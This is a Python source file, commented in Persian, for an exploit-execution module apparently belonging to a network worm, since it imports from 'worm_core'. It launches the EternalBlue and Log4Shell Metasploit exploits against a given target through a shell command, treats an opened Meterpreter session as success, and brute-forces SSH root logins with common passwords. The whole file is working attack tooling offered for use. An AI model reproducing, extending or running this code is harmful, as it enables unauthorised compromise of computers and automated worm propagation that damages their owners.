import subprocess
import requests
from worm_core import Action
from dataclasses import dataclass

@dataclass
class ExecutionResult:
    success: bool
    output: str
    session_id: str = None

class ExecutorModule:
    def __init__(self, config):
        self.config = config
        self.connect_msfrpc()
    
    def connect_msfrpc(self):
        """اتصال به سرور RPC Metasploit"""
        self.msf_session = None
        try:
            # فرض می‌کنیم msfrpcd در حال اجراست (msfrpcd -P password -U msf)
            self.rpc_url = f"http://{self.config.MSF_RPC_HOST}:{self.config.MSF_RPC_PORT}/api/"
            self.auth = (self.config.MSF_RPC_USER, self.config.MSF_RPC_PASS)
        except:
            pass
    
    def execute(self, action: Action) -> ExecutionResult:
        target = action.parameters.get("target")
        if action.name == "eternalblue":
            return self.run_metasploit_exploit("exploit/windows/smb/ms17_010_eternalblue", {"RHOSTS": target})
        elif action.name == "log4shell":
            return self.run_metasploit_exploit("exploit/multi/http/log4shell_header_injection", {"RHOSTS": target})
        elif action.name == "ssh_bruteforce":
            return self.ssh_bruteforce(target)
        else:
            return ExecutionResult(False, "No valid exploit")
    
    def run_metasploit_exploit(self, exploit_path, options) -> ExecutionResult:
        """اجرای اکسپلویت از طریق msfrpc"""
        # پیاده‌سازی ساده: فراخوانی خط فرمان msfconsole (برای نمونه)
        # در عمل بهتر است از کتابخانه pymsfrpc استفاده کنید
        cmd = f"msfconsole -q -x 'use {exploit_path}; set RHOSTS {options['RHOSTS']}; run; exit'"
        try:
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            success = "Meterpreter session" in result.stdout
            return ExecutionResult(success, result.stdout)
        except Exception as e:
            return ExecutionResult(False, str(e))
    
    def ssh_bruteforce(self, target):
        # استفاده از paramiko برای حمله دیکشنری ساده
        import paramiko
        common_passwords = ["password", "123456", "admin", "root"]
        for pwd in common_passwords:
            try:
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                ssh.connect(target, username="root", password=pwd, timeout=5)
                ssh.close()
                return ExecutionResult(True, f"SSH success with password {pwd}")
            except:
                continue
        return ExecutionResult(False, "SSH bruteforce failed")